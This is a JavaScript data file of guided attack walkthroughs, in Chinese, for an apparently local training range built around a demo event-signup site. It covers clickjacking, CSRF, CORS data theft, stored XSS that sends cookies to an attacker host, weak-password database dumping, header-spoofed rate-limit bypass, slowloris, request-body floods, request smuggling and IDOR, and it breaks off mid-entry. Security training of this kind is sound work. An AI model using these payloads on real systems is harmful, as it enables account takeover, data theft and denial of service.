window.RANGE_STEPS = {
  "clickjack": [
    {
      "label": "查看目标页面",
      "does": "在浏览器中打开演示站的「账户」页面，按 F12 切换到「元素」面板，选中「危险操作」卡片中的「注销账户」按钮",
      "why": "该按钮宽 108、高 48，上边缘距窗口顶部 754；页面主体固定 900 宽并居中，按钮左边缘在中心线左侧 407px",
      "hot": [
        "宽 108",
        "高 48",
        "754",
        "407"
      ],
      "lines": [
        "在「控制台」执行 document.querySelector(\".dangerbtn\").getBoundingClientRect()，可一次取得 left、top、width、height",
        "演示站样式里给 html 加了 scrollbar-gutter: stable，滚动条固定占位，页面居中宽度不随滚动条出现与否摆动",
        "诱饵画在攻击页上，两个页面共用同一条中心线，所以用 calc(50% - 407px) 定位，不照抄 left 的绝对值",
        "top 754 只与页面上方内容高度有关，内容增减都会改变该值，演示前按当前窗口重量一次"
      ]
    },
    {
      "label": "确认页面可被嵌入",
      "does": "切换到「网络」面板，刷新页面，选中 account 请求，查看「响应标头」",
      "why": "响应标头中没有 X-Frame-Options，说明该页面允许被其他网站嵌入 iframe",
      "hot": [
        "没有 X-Frame-Options"
      ]
    },
    {
      "label": "攻击机：写入攻击页面",
      "does": "在攻击机容器中执行以下命令",
      "why": "在攻击机的 /work 目录下创建攻击页面文件",
      "cmd": "cat > /work/jack.html <<'EOF'"
    },
    {
      "label": "撰写页面代码",
      "does": "粘贴以下内容并回车",
      "why": "iframe 铺满窗口直接显示账户页，诱饵按钮「保存资料」按中心线偏移盖在「注销账户」上；两者尺寸一致，位置由同一组数值决定",
      "cmd": "<meta charset=\"utf-8\">\n<style>\n  body { margin:0; }\n  iframe { position:absolute; inset:0; width:100%; height:100%; border:0; }\n  .decoy {\n    position:absolute;\n    left:calc(50% - 407px);\n    top:754px;\n    width:108px;\n    height:48px;\n    border:0;\n    border-radius:10px;\n    background:#c66b3d;\n    color:#fff;\n    font-size:15px;\n    pointer-events:none;\n  }\n</style>\n<iframe src=\"http://127.0.0.1:19002/account\"></iframe>\n<button class=\"decoy\">保存资料</button>",
      "hot": [
        "407",
        "754",
        "108",
        "48"
      ],
      "hotcode": [
        "left:calc(50% - 407px)",
        "top:754px",
        "width:108px",
        "height:48px",
        "pointer-events:none"
      ],
      "lines": [
        "iframe 使用 position: absolute 与 inset: 0 铺满窗口，页面外观与真实账户页一致",
        "left: calc(50% - 407px)：窗口中心线减 407px 即按钮左边缘，攻击页与账户页共用这条中心线",
        "top: 754px、width: 108px、height: 48px：与第 1 步测量结果一致",
        "pointer-events: none：诱饵不接收点击，点击落到下层 iframe 的真实按钮上"
      ]
    },
    {
      "label": "结束输入",
      "does": "单独输入一行 EOF 并回车",
      "why": "文件写入完成",
      "cmd": "EOF"
    },
    {
      "label": "攻击机：启动静态服务",
      "does": "在攻击机容器中执行以下命令，并保持该窗口开启",
      "why": "将 /work 目录发布为 8080 端口，映射到宿主机的 18081",
      "cmd": "python3 -m http.server 8080 --directory /work"
    },
    {
      "label": "以受害者身份打开",
      "does": "在浏览器中打开 http://127.0.0.1:18081/jack.html",
      "why": "页面显示的是账户页，原本「注销账户」的位置换成了「保存资料」按钮",
      "url": "http://127.0.0.1:18081/jack.html",
      "hot": [
        "http://127.0.0.1:18081/jack.html"
      ]
    },
    {
      "label": "点击诱饵按钮并核对结果",
      "does": "点击「保存资料」，随后刷新演示站的「账户」页",
      "why": "页面显示「账户已注销」，姓名、手机号与全部报名记录均已清空；受害者认为在执行保存操作，实际触发的是账户注销，且无法撤销",
      "hot": [
        "账户已注销",
        "均已清空",
        "无法撤销"
      ]
    }
  ],
  "csrf": [
    {
      "label": "查看取消报名的请求",
      "does": "在浏览器中打开「我的报名」页，切换到「网络」面板，点击一次「取消报名」，记录该请求",
      "why": "取消报名是一条 GET 请求，地址中只带事件编号，没有令牌，也不校验来源",
      "hot": [
        "GET",
        "事件编号",
        "没有令牌",
        "不校验来源"
      ],
      "lines": [
        "请求行为 GET /cancel?event=1，浏览器地址栏直接访问同一地址也能取消",
        "请求中没有 CSRF 令牌，也没有 Referer 或 Origin 校验",
        "服务端只依据 cookie 判断是谁，任何能触发该地址的一方都会以受害者身份执行"
      ]
    },
    {
      "label": "确认缺陷条件",
      "does": "检查该请求的方法与来源校验",
      "why": "写操作使用 GET 且未校验来源：其他网站放置一条链接，浏览器携带受害者 cookie 访问该地址即完成取消",
      "hot": [
        "写操作使用 GET",
        "未校验来源"
      ]
    },
    {
      "label": "攻击机：写入攻击页面",
      "does": "在攻击机容器中执行以下命令",
      "why": "在攻击机的 /work 目录下创建攻击页面文件",
      "cmd": "cat > /work/evil.html <<'EOF'"
    },
    {
      "label": "撰写恶意链接",
      "does": "粘贴以下内容并回车",
      "why": "页面中只有一条链接，受害者点击后，浏览器携带其 cookie 向取消地址发出请求",
      "cmd": "<a href=\"http://localhost:19001/cancel?event=1\">领取优惠券</a>",
      "hot": [
        "一条链接"
      ],
      "hotcode": [
        "cancel?event=1"
      ]
    },
    {
      "label": "结束输入",
      "does": "单独输入一行 EOF 并回车",
      "why": "文件写入完成",
      "cmd": "EOF"
    },
    {
      "label": "攻击机：启动静态服务",
      "does": "在攻击机容器中执行以下命令，并保持该窗口开启",
      "why": "将 /work 目录发布为 8080 端口，映射到宿主机的 18081",
      "cmd": "python3 -m http.server 8080 --directory /work"
    },
    {
      "label": "以受害者身份打开",
      "does": "在浏览器中打开「我的报名」页，确认存在报名记录",
      "why": "取消操作执行前，报名记录处于正常状态",
      "hot": [
        "确认存在报名记录"
      ]
    },
    {
      "label": "打开恶意页面",
      "does": "在浏览器中打开 http://127.0.0.1:18081/evil.html，点击页面中的链接",
      "why": "浏览器携带受害者的 cookie 发出取消请求",
      "url": "http://127.0.0.1:18081/evil.html",
      "hot": [
        "携带受害者的 cookie",
        "http://127.0.0.1:18081/evil.html"
      ]
    },
    {
      "label": "回到演示页核对",
      "does": "刷新「我的报名」页",
      "why": "报名记录已被删除，受害者未执行任何操作",
      "hot": [
        "报名记录已被删除",
        "未执行任何操作"
      ]
    }
  ],
  "cors-read": [
    {
      "label": "找到页面自己发的资料请求",
      "does": "打开「账户资料」页，按 F12 切到「网络」面板，刷新页面；列表里会多出一条叫 profile 的请求，点它，再切到「响应」标签",
      "why": "这条请求不是你点的，是页面加载时自己发出去的。响应里是一段 JSON，姓名、手机号、身份证号、单位都在里面。\n页面顶部显示的身份证号是打了星号的，而这段 JSON 里是完整号码——打码只是浏览器显示时做的处理，服务端给的始终是完整值。\n所以真正值钱的是这段响应，不是页面上那个打码的号码。",
      "hot": [
        "profile",
        "姓名、手机号、身份证号",
        "完整号码"
      ]
    },
    {
      "label": "查看该请求的响应放行了哪个来源",
      "does": "还是这条 profile 请求，切到「响应标头」，在上百行头里找 Access-Control-Allow-Origin 和 Access-Control-Allow-Credentials 这两行",
      "why": "第一行 Access-Control-Allow-Origin 写的是 http://127.0.0.1:18081，意思是「18081 这个网站可以读我的响应」。\n第二行 Access-Control-Allow-Credentials 是 true，意思是「读的时候可以带上用户的 cookie」。\n两行合起来就是：只要有人打开 18081 上的网页，那个网页就能以这个用户的身份读到完整资料。即为跨站读取能成立的原因。",
      "hot": [
        "Access-Control-Allow-Origin",
        "Access-Control-Allow-Credentials",
        "18081"
      ]
    },
    {
      "label": "攻击机：写入攻击页面",
      "does": "在攻击机容器中执行以下命令",
      "why": "在攻击机的 /work 目录下创建攻击页面文件",
      "cmd": "cat > /work/cors.html <<'EOF'"
    },
    {
      "label": "撰写代码",
      "does": "粘贴以下内容并回车",
      "why": "攻击页放在 127.0.0.1:18081 上，正好是服务端放行的那个来源；页面里的 fetch 带上 credentials: include，浏览器就会把受害者的 cookie 一起发出去",
      "cmd": "<meta charset=\"utf-8\">\n<h1>活动报名 · 资料更新</h1>\n<p>请先确认账户资料，然后继续。</p>\n<button id=\"go\">确认资料</button>\n<pre id=\"out\"></pre>\n<script>\ndocument.getElementById('go').addEventListener('click', function () {\n  fetch('http://localhost:19007/api/profile', { credentials: 'include' })\n    .then(function (r) { return r.json(); })\n    .then(function (d) {\n      document.getElementById('out').textContent =\n        '姓名：' + d.name + '　手机号：' + d.phone +\n        '　身份证号：' + d.id_card + '　单位：' + d.org;\n    })\n    .catch(function (e) { document.getElementById('out').textContent = '读不到：' + e.message; });\n});\n</script>",
      "hot": [
        "127.0.0.1:18081",
        "完整资料"
      ],
      "hotcode": [
        "/api/profile",
        "credentials: 'include'",
        "d.id_card"
      ],
      "note": "请求地址来自第 1 步 F12 里看到的那个接口；credentials 设为 include，表示带上受害者的 cookie，服务端才知道这份资料是谁的；r.json() 把响应解析成对象，直接取姓名、手机号、身份证号、单位四个字段；catch 是浏览器拦下请求时的分支，会显示「读不到」。"
    },
    {
      "label": "结束输入",
      "does": "单独输入一行 EOF 并回车",
      "why": "文件写入完成",
      "cmd": "EOF"
    },
    {
      "label": "攻击机：启动静态服务",
      "does": "在攻击机容器中执行以下命令，并保持该窗口开启",
      "why": "将 /work 目录发布为 8080 端口，映射到宿主机的 18081",
      "cmd": "python3 -m http.server 8080 --directory /work"
    },
    {
      "label": "以受害者身份打开",
      "does": "打开账户资料页",
      "why": "这个页面就是受害者自己的资料"
    },
    {
      "label": "打开恶意页面",
      "does": "在浏览器中打开 http://127.0.0.1:18081/cors.html，点「读取账户资料」",
      "why": "页面上显示出读到的姓名、手机号、单位",
      "url": "http://127.0.0.1:18081/cors.html",
      "hot": [
        "http://127.0.0.1:18081/cors.html"
      ]
    }
  ],
  "tamper": [
    {
      "label": "查看报名表单",
      "does": "浏览器打开活动详情页，按 F12 切到「元素」面板，找到 <form method=\"post\" action=\"/signup\"> 这一行，点它左边的三角把它展开；展开后前两行就是两个隐藏输入，第二个是 type=hidden、name=status",
      "why": "这两个输入的值会跟着提交一起发出去：event 是活动编号，status 就是报名状态，现在写的是「待审核」。\n报名该不该通过，本来应该由服务端审核后决定，这里却由页面提交、服务端照收，等于把审核结果交给了浏览器。所以把 status 的值改成「已通过」，审核环节就被跳过。",
      "hot": [
        "type=hidden",
        "status",
        "待审核",
        "已通过"
      ]
    },
    {
      "label": "攻击机：修改状态后提交",
      "does": "在攻击机容器中执行以下命令",
      "why": "请求中把 status 换成「已通过」，服务端照收，报名记录直接进入已通过状态",
      "cmd": "curl -s -o /dev/null -w \"HTTP %{http_code}\\n\" -X POST \\\n  --data-urlencode \"event=1\" --data-urlencode \"name=张三\" \\\n  --data-urlencode \"phone=13800000001\" --data-urlencode \"org=产品部\" \\\n  --data-urlencode \"note=测试\" --data-urlencode \"status=已通过\" \\\n  'http://10.20.10.32:8000/signup?device=alice-0001'",
      "hot": [
        "已通过"
      ],
      "hotcode": [
        "status=已通过"
      ]
    },
    {
      "label": "查看结果",
      "does": "在浏览器中打开「我的报名」页",
      "why": "状态显示为「已通过」，审核环节被绕过",
      "hot": [
        "已通过",
        "审核环节被绕过"
      ]
    }
  ],
  "xss": [
    {
      "label": "查看名单页",
      "does": "在浏览器中打开报名名单页，切换到「元素」面板，查看备注列",
      "why": "备注在模板里用 | safe 输出，Jinja2 的自动转义被关掉，数据库里存的 HTML 会原样进入页面",
      "hot": [
        "| safe",
        "自动转义被关掉",
        "原样进入页面"
      ],
      "lines": [
        "模板位置：deploy/range/demos/xss/templates/list.html，备注那一格写的是 {{ r.note | safe }}",
        "其他字段没有加 | safe，会被转义成文本，只有备注是原样输出",
        "任何人在备注里写一段脚本，所有打开名单页的人都会执行"
      ]
    },
    {
      "label": "攻击机：启动收包服务",
      "does": "在攻击机容器中执行以下命令，并保持该窗口开启",
      "why": "启动一个收包服务，脚本执行时会把访问者的 cookie 发到这台服务上",
      "cmd": "python3 -m http.server 8080 --directory /work"
    },
    {
      "label": "攻击机：提交带脚本的报名",
      "does": "在攻击机容器中执行以下命令",
      "why": "备注里带一段脚本，服务端原样入库；名单页渲染备注时脚本执行，把 cookie 发到攻击机",
      "cmd": "curl -s -o /dev/null -w \"HTTP %{http_code}\\n\" -X POST \\\n  --data-urlencode \"event=1\" --data-urlencode \"name=张三\" \\\n  --data-urlencode \"phone=13800000001\" --data-urlencode \"org=产品部\" \\\n  --data-urlencode 'note=<script>new Image().src=\"http://127.0.0.1:18081/steal?c=\"+document.cookie</script>' \\\n  'http://10.20.10.31:8000/signup?device=alice-0001'",
      "hot": [
        "原样入库",
        "document.cookie"
      ],
      "hotcode": [
        "<script>",
        "document.cookie"
      ]
    },
    {
      "label": "打开报名名单页",
      "does": "在浏览器中打开报名名单页",
      "why": "脚本在打开页面的浏览器中执行",
      "hot": [
        "脚本在打开页面的浏览器中执行"
      ]
    },
    {
      "label": "查看收包记录",
      "does": "查看攻击机窗口的输出",
      "why": "出现 GET /steal?c=device=alice-0001，访问者的 cookie 已被发送到攻击机",
      "hot": [
        "/steal?c=device",
        "cookie 已被发送"
      ]
    }
  ],
  "direct-origin": [
    {
      "label": "在宿主机直接连接后端端口",
      "does": "在宿主机命令行执行以下命令",
      "why": "返回 200，说明 8000 端口被直接发布到了宿主机；这一层完全没有经过网关",
      "cmd": "curl -s -o /dev/null -w \"%{http_code}\\n\" http://127.0.0.1:18083/api/v1/health",
      "hot": [
        "200",
        "8000 端口",
        "没有经过网关"
      ]
    },
    {
      "label": "查看容器端口映射",
      "does": "在宿主机命令行执行以下命令",
      "why": "输出里出现 127.0.0.1:18083->8000，后端端口确实发布到了宿主机",
      "cmd": "docker port range-backend",
      "hot": [
        "18083->8000",
        "发布到了宿主机"
      ]
    },
    {
      "label": "读取全部报名",
      "does": "在宿主机命令行执行以下命令",
      "why": "不经网关直接读到全部报名记录，含姓名、手机号、完整身份证号与单位",
      "cmd": "curl -s http://127.0.0.1:18083/api/v1/signups/all | head -c 400",
      "hot": [
        "姓名",
        "手机号",
        "完整身份证号"
      ],
      "hotcode": [
        "/api/v1/signups/all"
      ]
    },
    {
      "label": "获取完整接口清单",
      "does": "在宿主机命令行执行以下命令",
      "why": "网关把 /docs 挡成 404，但直连后端时文档页返回 200，整份接口清单直接可读",
      "cmd": "curl -s -o /dev/null -w \"gw:%{http_code}\\n\" -k https://127.0.0.1/docs\ncurl -s -o /dev/null -w \"direct:%{http_code}\\n\" http://127.0.0.1:18083/docs",
      "hot": [
        "/docs",
        "404",
        "200"
      ]
    },
    {
      "label": "查看网关日志",
      "does": "在宿主机命令行执行以下命令",
      "why": "日志里只有刚才那条 404，直连读到的报名记录一条都没记，出事查不到人",
      "cmd": "docker logs range-gateway --tail 8 | grep signups",
      "hot": [
        "只有刚才那条 404",
        "一条都没记"
      ]
    }
  ],
  "direct-db": [
    {
      "label": "扫描数据库端口",
      "does": "在攻击机容器中执行以下命令",
      "why": "3306 开着，说明库直接暴露在攻击段上",
      "cmd": "nmap -p 3306 10.20.10.41",
      "hot": [
        "3306",
        "open"
      ],
      "lines": [
        "nmap 只扫一个端口，速度快",
        "open 说明攻击段能直接连到数据库，不需要经过网关",
        "3306 是 MySQL 默认端口，靶标段里那台库的地址是 10.20.10.41"
      ]
    },
    {
      "label": "使用弱口令登录",
      "does": "在攻击机容器中执行以下命令",
      "why": "弱口令 range/range123 直接登录成功，返回 range@% 和数据库版本",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 -e \"select current_user(), @@version;\"",
      "hot": [
        "range/range123",
        "登录成功"
      ],
      "lines": [
        "--ssl=0：服务端用自签证书，客户端默认校验证书会报 TLS 错误，这里跳过加密协商",
        "-h 指定目标地址，-u 账号，-p 后面直接跟口令（不留空格）",
        "-e 把 SQL 写在命令行里，执行完就退出"
      ]
    },
    {
      "label": "查看库中的表",
      "does": "在攻击机容器中继续执行以下命令",
      "why": "先确认库内的表结构，再选取敏感表",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 symbiont -e \"show tables like 'range_%';\"",
      "hot": [
        "range_%",
        "表结构"
      ],
      "lines": [
        "最后的 symbiont 是库名，等价于连上以后执行 use symbiont",
        "show tables 列出所有表名"
      ]
    },
    {
      "label": "读取用户数据",
      "does": "在攻击机容器中继续执行以下命令",
      "why": "整表可读，即通常所说的拖库；身份证号是完整值",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 symbiont -e \"select device_id,name,phone,id_card from range_users limit 20;\"",
      "hot": [
        "整表可读",
        "拖库",
        "完整值"
      ],
      "lines": [
        "limit 20 先查看前 20 条，确认能读就不用全拖",
        "只读账号也能整表读，说明权限给大了"
      ]
    }
  ],
  "rate-bypass": [
    {
      "label": "查看限流依据",
      "does": "在攻击机容器中执行以下命令，看网关配置里的限流键",
      "why": "键写的是 X-Forwarded-For，这个头客户端能自己写",
      "cmd": "docker exec range-gateway grep limit_req_zone /etc/nginx/conf.d/default.conf",
      "hot": [
        "X-Forwarded-For",
        "客户端能自己写"
      ]
    },
    {
      "label": "同一身份发起 40 次请求",
      "does": "在攻击机容器中执行以下命令",
      "why": "同一个 XFF，按 8r/s 应该出现 429",
      "cmd": "for i in $(seq 1 40); do curl -k -s -o /dev/null -w \"%{http_code}\\n\" -H \"X-Forwarded-For: 6.6.6.6\" https://10.20.10.10:8443/api/v1/health; done | sort | uniq -c",
      "hot": [
        "429",
        "8r/s"
      ]
    },
    {
      "label": "更换身份再发起 40 次请求",
      "does": "在攻击机容器中执行以下命令",
      "why": "每个请求换一个 XFF，等于每次都换了个人",
      "cmd": "for i in $(seq 1 40); do curl -k -s -o /dev/null -w \"%{http_code}\\n\" -H \"X-Forwarded-For: 6.6.6.$i\" https://10.20.10.10:8443/api/v1/health; done | sort | uniq -c",
      "hot": [
        "每个请求更换一个 XFF",
        "全都是 200"
      ],
      "lines": [
        "循环里把 XFF 的最后一段换成 $i",
        "40 个请求落在 40 个不同的限流键上",
        "结果全是 200，没有一个 429"
      ]
    }
  ],
  "xff": [
    {
      "label": "查看接口回显",
      "does": "在浏览器中打开 https://localhost/api/v1/health，F12 →「网络」→「响应」",
      "why": "正文里的 client_ip 是后端认定的来源",
      "hot": [
        "client_ip",
        "后端认定的来源"
      ]
    },
    {
      "label": "在控制台尝试伪造",
      "does": "F12 →「控制台」，粘这一行回车",
      "why": "浏览器禁止页面设置这类请求头",
      "cmd": "fetch('https://localhost/api/v1/health', { headers: { 'X-Forwarded-For': '6.6.6.6' } })",
      "hot": [
        "禁止页面设置",
        "请求头"
      ],
      "lines": [
        "fetch 发一次同源 GET，试着把 X-Forwarded-For 设成 6.6.6.6",
        "这一步用来确认浏览器里能不能自己指定这个头",
        "结果以接口回显的 client_ip 为准"
      ]
    },
    {
      "label": "攻击机：携带伪造头发起请求",
      "does": "在攻击机容器中执行以下命令",
      "why": "终端不受浏览器限制",
      "cmd": "curl -k -s -H \"X-Forwarded-For: 6.6.6.6\" https://10.20.10.10:8443/api/v1/health",
      "hot": [
        "6.6.6.6",
        "终端不受浏览器请求头限制"
      ],
      "note": "curl 里的 /api/v1/health，是 F12「网络」里那条请求的地址。"
    },
    {
      "label": "查看 client_ip",
      "does": "回显里的 client_ip 变成 6.6.6.6",
      "why": "网关把客户端给的头原样往后传",
      "hot": [
        "6.6.6.6",
        "原样向后传递"
      ]
    }
  ],
  "burst": [
    {
      "label": "并发发起 100 个请求",
      "does": "在攻击机容器中执行以下命令",
      "why": "网关不限并发，全都会转给后端",
      "cmd": "for i in $(seq 1 100); do curl -k -s -o /dev/null -w \"%{http_code}\\n\" https://10.20.10.10:8443/api/v1/saves/0 -H \"X-Device-Id: burst-$i\" & done | sort | uniq -c",
      "hot": [
        "100",
        "不限制并发"
      ],
      "lines": [
        "行尾的 & 把请求放进后台，100 个同时发",
        "每个请求带不同的设备 id，避免落同一个存档",
        "按状态码计数"
      ]
    },
    {
      "label": "同时测量正常请求",
      "does": "另开一个攻击机窗口，压测时连续测一个普通请求的耗时",
      "why": "并发把后端占满，正常用户就变慢",
      "cmd": "for i in 1 2 3 4 5; do curl -k -s -o /dev/null -w \"%{http_code} %{time_total}s\\n\" https://10.20.10.10:8443/api/v1/health; done",
      "hot": [
        "耗时",
        "占满"
      ]
    }
  ],
  "body": [
    {
      "label": "生成超大请求体",
      "does": "在攻击机容器中执行以下命令",
      "why": "50MB 的 JSON，业务正常请求只有几百字节",
      "cmd": "python3 -c \"open('/work/big.json','w').write('{\\\"save_data\\\":{\\\"pad\\\":\\\"' + 'x'*50*1024*1024 + '\\\"}}')\"",
      "hot": [
        "50MB",
        "不设请求体上限"
      ],
      "lines": [
        "'x'*50*1024*1024 生成 50MB 的填充串",
        "包成 {\"save_data\": {...}} 的接口结构",
        "写进 /work/big.json"
      ]
    },
    {
      "label": "发送到接口",
      "does": "在攻击机容器命令行接着执行以下命令",
      "why": "网关不设上限，整个包会被收下",
      "cmd": "curl -k -s -o /dev/null -w \"HTTP %{http_code} 用时 %{time_total}s\\n\" -X PUT --data-binary @/work/big.json -H \"Content-Type: application/json\" -H \"X-Device-Id: body-probe-01\" https://10.20.10.10:8443/api/v1/saves/0",
      "hot": [
        "200",
        "被接收"
      ],
      "lines": [
        "--data-binary 把整个文件当正文发",
        "-w 里的 %{http_code} 和 %{time_total} 直接给出状态码和耗时",
        "回 200 说明 50MB 被收下了，回 413 才是网关拦住了"
      ]
    },
    {
      "label": "查看后端处理耗时",
      "does": "再发一次，看耗时涨了多少",
      "why": "包越大，后端读写和序列化越慢",
      "cmd": "curl -k -s -o /dev/null -w \"HTTP %{http_code} 用时 %{time_total}s\\n\" -X PUT --data-binary @/work/big.json -H \"Content-Type: application/json\" -H \"X-Device-Id: body-probe-02\" https://10.20.10.10:8443/api/v1/saves/0",
      "hot": [
        "耗时",
        "越长"
      ]
    }
  ],
  "slow": [
    {
      "label": "建立 300 个半截连接",
      "does": "在攻击机容器中执行以下命令，执行期间保持该进程",
      "why": "每个连接只发送一半请求头，长期占用一个连接位；本关超时被放到 300 秒，单个连接能占满 5 分钟",
      "cmd": "python3 - <<'PY'\nimport socket, time\nconns = []\nfor i in range(300):\n    s = socket.create_connection(('10.20.10.10', 8443), timeout=5)\n    s.sendall(b'GET /api/v1/health HTTP/1.1\\r\\nHost: localhost\\r\\n')\n    conns.append(s)\nprint('已占住', len(conns), '个连接，保持 120 秒')\ntime.sleep(120)\nPY",
      "hot": [
        "300 个",
        "占用一个连接位",
        "300 秒"
      ],
      "hotcode": [
        "range(300)",
        "sleep(120)"
      ],
      "lines": [
        "create_connection 建立 20 条 TCP 连接",
        "每条只发请求行和部分头，不发结尾空行，请求永远不完整",
        "然后 sleep，连接一直挂着"
      ]
    },
    {
      "label": "测量正常请求",
      "does": "另开一个攻击机窗口，执行以下命令",
      "why": "连接位被占满，正常请求被拒",
      "cmd": "curl -k -s -o /dev/null -w \"HTTP %{http_code}\\n\" https://10.20.10.10:8443/api/v1/health",
      "hot": [
        "被拒绝"
      ]
    }
  ],
  "smuggling": [
    {
      "label": "确认旧版链路在跑",
      "does": "在攻击机容器中执行以下命令",
      "why": "这一关打的是单独的旧版链路（代理 + 后端），返回 200 说明链路在跑",
      "cmd": "curl -s -o /dev/null -w \"%{http_code}\\n\" http://10.20.10.11:8080/api/v1/health",
      "hot": [
        "单独的旧版链路",
        "200"
      ]
    },
    {
      "label": "构造夹带报文",
      "does": "在攻击机容器中执行以下命令",
      "why": "Content-Length 只声明 4 字节，后面又塞了一条 DELETE；代理按长度算一条请求，后端会把后面那截当成下一条请求执行",
      "cmd": "python3 - <<'PY'\nimport socket\npayload = (\n    b\"POST /api/v1/signups HTTP/1.1\\r\\n\"\n    b\"Host: range\\r\\n\"\n    b\"Content-Length: 4\\r\\n\"\n    b\"\\r\\n\"\n    b\"0\\r\\n\\r\\n\"\n    b\"DELETE /api/v1/admin/users/1 HTTP/1.1\\r\\n\"\n    b\"Host: range\\r\\n\\r\\n\"\n)\ns = socket.create_connection((\"10.20.10.11\", 8080), timeout=5)\ns.sendall(payload)\nprint(s.recv(300).decode(\"utf-8\", \"replace\").split(\"\\r\\n\")[0])\ns.close()\nPY",
      "hot": [
        "Content-Length",
        "4 字节",
        "夹带",
        "DELETE"
      ],
      "hotcode": [
        "Content-Length: 4",
        "DELETE /api/v1/admin/users/1"
      ]
    },
    {
      "label": "对比两层各自解析到几条",
      "does": "在攻击机容器中执行以下命令",
      "why": "代理只记了 1 条请求，后端却解析出 2 条：第二条 DELETE 是攻击者夹带进去的，前端根本没看见",
      "cmd": "curl -s http://10.20.10.11:8082/",
      "hot": [
        "代理只记了 1 条",
        "后端解析出 2 条",
        "DELETE"
      ]
    },
    {
      "label": "记录结论",
      "does": "对照上面两层的记录",
      "why": "一条报文进去，后端执行了两条请求；夹带的那条可以换成读别人资料或改别人报名的接口，前端与日志都查不到",
      "hot": [
        "一条报文",
        "执行了两条请求",
        "查不到"
      ],
      "lines": [
        "走私成立的前提是前后两层对报文边界的判断不一致：代理按 Content-Length，后端按自己的规则往下切",
        "现实里的危害主要是绕过前端的鉴权与限流：夹带的请求由后端直接执行，前面的网关看不到",
        "这一关的旧版链路是单独一个容器（range-smuggling-legacy），只在演示这一关时启动"
      ]
    }
  ],
  "noauth-write": [
    {
      "label": "查看报名接口",
      "does": "在浏览器中打开活动详情页，提交一次报名，切换到「网络」面板查看 POST /signup 请求",
      "why": "请求里只有一个设备号，没有登录态也没有令牌；服务端按这个设备号决定写谁的报名",
      "hot": [
        "POST /signup",
        "只有一个设备号",
        "没有登录态"
      ],
      "lines": [
        "请求地址形如 /signup?device=alice-0001，设备号写在查询串里",
        "服务端在写入前会先建号：users 表里没有这个设备号就直接插一条",
        "设备号是普通字符串，随便编一个也能通过"
      ]
    },
    {
      "label": "攻击机：用不存在的设备提交",
      "does": "在攻击机容器中执行以下命令",
      "why": "设备号 attacker-0001 是虚构的，服务端为它新建账号并写入报名，攻击者没有经过任何注册流程",
      "cmd": "curl -s -o /dev/null -w \"HTTP %{http_code}\\n\" -X POST \\\n  --data-urlencode \"event=1\" --data-urlencode \"name=陌生人\" \\\n  --data-urlencode \"phone=13900000000\" --data-urlencode \"org=外部\" \\\n  --data-urlencode \"id_card=999999199001010000\" --data-urlencode \"note=未授权写入\" \\\n  'http://10.20.10.34:8000/signup?device=attacker-0001'",
      "hot": [
        "attacker-0001",
        "新建账号"
      ],
      "hotcode": [
        "device=attacker-0001"
      ]
    },
    {
      "label": "查看后台报名列表",
      "does": "在浏览器中打开后台页面",
      "why": "账号数比种子数据多出 1 个，列表中出现 attacker-0001 的账号与报名记录",
      "hot": [
        "多出 1 个",
        "attacker-0001"
      ]
    }
  ],
  "guess-id": [
    {
      "label": "查看请求地址",
      "does": "在浏览器中打开「我的报名」页，切换到「网络」面板查看请求地址",
      "why": "请求地址中携带 device 参数，服务端按这个参数决定返回谁的报名记录",
      "hot": [
        "device 参数",
        "决定返回谁的报名记录"
      ],
      "lines": [
        "请求形如 /my?device=alice-0001，设备号是普通字符串",
        "服务端优先采用地址里的 device，其次才看 cookie",
        "把参数换一个值，返回的就是另一个人的记录"
      ]
    },
    {
      "label": "攻击机：更换 device 参数",
      "does": "在攻击机容器中执行以下命令",
      "why": "把 device 换成 bob-0002，返回的是李四的报名记录；设备号连续可猜，逐个替换即可批量读取",
      "cmd": "curl -s 'http://10.20.10.33:8000/my?device=bob-0002' | grep -o '姓名：[^<]*\\|手机号：[^<]*\\|身份证号：[^<]*' | head -6",
      "hot": [
        "bob-0002",
        "李四",
        "连续可猜"
      ],
      "hotcode": [
        "device=bob-0002"
      ]
    },
    {
      "label": "查看返回内容",
      "does": "查看命令输出",
      "why": "输出中出现李四的姓名、手机号与完整身份证号",
      "hot": [
        "姓名",
        "手机号",
        "完整身份证号"
      ]
    }
  ],
  "base-rev": [
    {
      "label": "读取一次报名",
      "does": "在攻击机容器中执行以下命令",
      "why": "响应中带 base_rev，表示这条报名当前是第几版",
      "cmd": "curl -k -s \"https://10.20.10.10:8443/api/v1/signups\" -H \"X-Device-Id: baserev-0001\"",
      "hot": [
        "base_rev"
      ],
      "note": "接口路径和 X-Device-Id 来自 F12「网络」里那条请求。"
    },
    {
      "label": "带版本号写入一次",
      "does": "在攻击机容器中继续执行以下命令",
      "why": "请求带 base_rev，服务端知道基于哪一版修改",
      "cmd": "curl -k -s -X POST \"https://10.20.10.10:8443/api/v1/signups\" -H \"Content-Type: application/json\" -H \"X-Device-Id: baserev-0001\" -d '{\"event_id\":1,\"note\":\"第一次报名\",\"base_rev\":0}'",
      "hot": [
        "base_rev",
        "基于哪一版修改"
      ],
      "note": "接口路径和 X-Device-Id 来自 F12「网络」里那条请求。"
    },
    {
      "label": "不带版本号再次写入",
      "does": "在攻击机容器中继续执行以下命令",
      "why": "该请求未携带 base_rev，服务端跳过冲突检查",
      "cmd": "curl -k -s -X POST \"https://10.20.10.10:8443/api/v1/signups\" -H \"Content-Type: application/json\" -H \"X-Device-Id: baserev-0001\" -d '{\"event_id\":1,\"note\":\"覆盖掉上一条\"}'",
      "hot": [
        "未携带 base_rev",
        "跳过冲突检查"
      ]
    },
    {
      "label": "查看结果",
      "does": "在攻击机容器中继续执行以下命令",
      "why": "第二次写入成功，base_rev 变成 2，前一次写入被覆盖，服务端没有报冲突",
      "cmd": "curl -k -s \"https://10.20.10.10:8443/api/v1/signups\" -H \"X-Device-Id: baserev-0001\"",
      "hot": [
        "base_rev 变成 2",
        "被覆盖",
        "没有报冲突"
      ]
    }
  ],
  "ts-forge": [
    {
      "label": "查看埋点请求体",
      "does": "在报名页提交一次报名，切换到「网络」面板查看审计请求",
      "why": "请求体里的 ts 是客户端自己填的可选字段",
      "hot": [
        "ts",
        "客户端自己填"
      ]
    },
    {
      "label": "攻击机：上报 ts=0",
      "does": "在攻击机容器中执行以下命令",
      "why": "时间参数没有范围校验，服务端直接用它计算入库时间",
